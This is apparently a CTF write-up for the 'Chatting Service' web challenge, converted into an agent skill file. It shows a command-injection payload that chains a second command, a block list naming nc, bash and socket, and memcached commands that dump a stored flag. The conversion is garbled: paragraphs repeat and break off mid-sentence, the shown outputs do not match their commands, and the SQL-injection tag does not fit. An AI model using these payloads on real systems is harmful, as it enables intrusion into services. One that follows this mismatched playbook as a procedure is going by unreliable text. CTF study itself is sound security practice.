---
id: challenge-chatting-service-415bfb
name: Chatting Service
description: Solved by: @siunam 82 solves / 250 points Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆
category: web
triggers: [chatting service, sql_injection, codegate ctf 2024 preliminary, chatting, service]
tools: [burpsuite, netcat, python, file, docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-685f5bcc99da
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Chatting Service

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-685f5bcc99da.json` (`TECH-E91E4F30F63AF905`)
**Source validation:** `imported`

## When to use

- Chatting Service
- sql_injection
- Codegate CTF 2024 Preliminary

## Steps

### 1. Enumeration

Index page: In here, we can see that we'll need to be authenticated in order to use the web application. Let's first click the "Signup" link to create a new account! Sign up page: Burp Suite HTTP history: When we clicked the "Register" button, it'll send a POST request to /signup with parameter username and password. After that, the web server respond to us with 2 new cookies, which are UserName and Session, as well as redirected us to the index page (/). Now, let's sign in to our newly created

```bash
# admin://whoami
cd /tmp &&whoami
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Codegate-CTF-2024-Preliminary/web/Chatting-Service)-[2024.06.02|18:35:14(HKT)] └> file for_user.zip ufor_user.zip: Zip archive data, at least v2.0 to extract, compression method=store ┌[siunam♥Mercury]-(~/ctf/Codegate-CTF-2024-Preliminary/web/Chatting-Service)-[2024.06.02|18:35:18(HKT)] └> unzip for_user.zip Archive: for_user.zip creating: Flask/ creating: Go/ creating: Memcache/ creating: Mysql/ inflating: docker-compose.yml creating: Flask/env/ creating: Flask/src/ inf

### 2. Enumeration (command 2)

Index page: In here, we can see that we'll need to be authenticated in order to use the web application. Let's first click the "Signup" link to create a new account! Sign up page: Burp Suite HTTP history: When we clicked the "Register" button, it'll send a POST request to /signup with parameter username and password. After that, the web server respond to us with 2 new cookies, which are UserName and Session, as well as redirected us to the index page (/). Now, let's sign in to our newly created

```python
filtered = ["memccat", "memcstat", "memcdump", "nc", "bash", "/bin", "/sh", "export", "env", "socket", "connect", "open", "set", "membash", "delete", "flush_all", "stats", "which" , "python", "perl", "rm", "mkdir", ".", "/"]
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Codegate-CTF-2024-Preliminary/web/Chatting-Service)-[2024.06.02|18:35:14(HKT)] └> file for_user.zip ufor_user.zip: Zip archive data, at least v2.0 to extract, compression method=store ┌[siunam♥Mercury]-(~/ctf/Codegate-CTF-2024-Preliminary/web/Chatting-Service)-[2024.06.02|18:35:18(HKT)] └> unzip for_user.zip Archive: for_user.zip creating: Flask/ creating: Go/ creating: Memcache/ creating: Mysql/ inflating: docker-compose.yml creating: Flask/env/ creating: Flask/src/ inf

### 3. Exploitation

Putting everything back together, we can get the flag via: 1. Register a new account at the Golang web application 2. Login and get the new session cookie's value at the Golang web application 3. Login to the exposed "internal" Flask web application with a command parameter that gets the flag Since we already done the first step, we can now first login to our new account and jot down the new session cookie's value: In my case, the new session cookie's value is 1798d735-438c-4513-8685-014f4df3f18

```bash
sudo apt install libmemcached-tools
memcstat --servers=127.0.0.1 #Get stats
memcdump --servers=127.0.0.1 #Get all items
memccat  --servers=127.0.0.1    #Get info inside the item(s)
```

**Expected:** output.

### 4. Exploitation (command 2)

Putting everything back together, we can get the flag via: 1. Register a new account at the Golang web application 2. Login and get the new session cookie's value at the Golang web application 3. Login to the exposed "internal" Flask web application with a command parameter that gets the flag Since we already done the first step, we can now first login to our new account and jot down the new session cookie's value: In my case, the new session cookie's value is 1798d735-438c-4513-8685-014f4df3f18

```bash
memccat --servers=127.0.0.1 flag
```

**Expected:** output.

### 5. Exploitation (command 3)

Putting everything back together, we can get the flag via: 1. Register a new account at the Golang web application 2. Login and get the new session cookie's value at the Golang web application 3. Login to the exposed "internal" Flask web application with a command parameter that gets the flag Since we already done the first step, we can now first login to our new account and jot down the new session cookie's value: In my case, the new session cookie's value is 1798d735-438c-4513-8685-014f4df3f18

```python
filtered = ["memccat", "memcstat", "memcdump", "nc", "bash", "/bin", "/sh", "export", "env", "socket", "connect", "open", "set", "membash", "delete", "flush_all", "stats", "which" , "python", "perl", "rm", "mkdir", ".", "/"]
```

**Expected:** output.

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
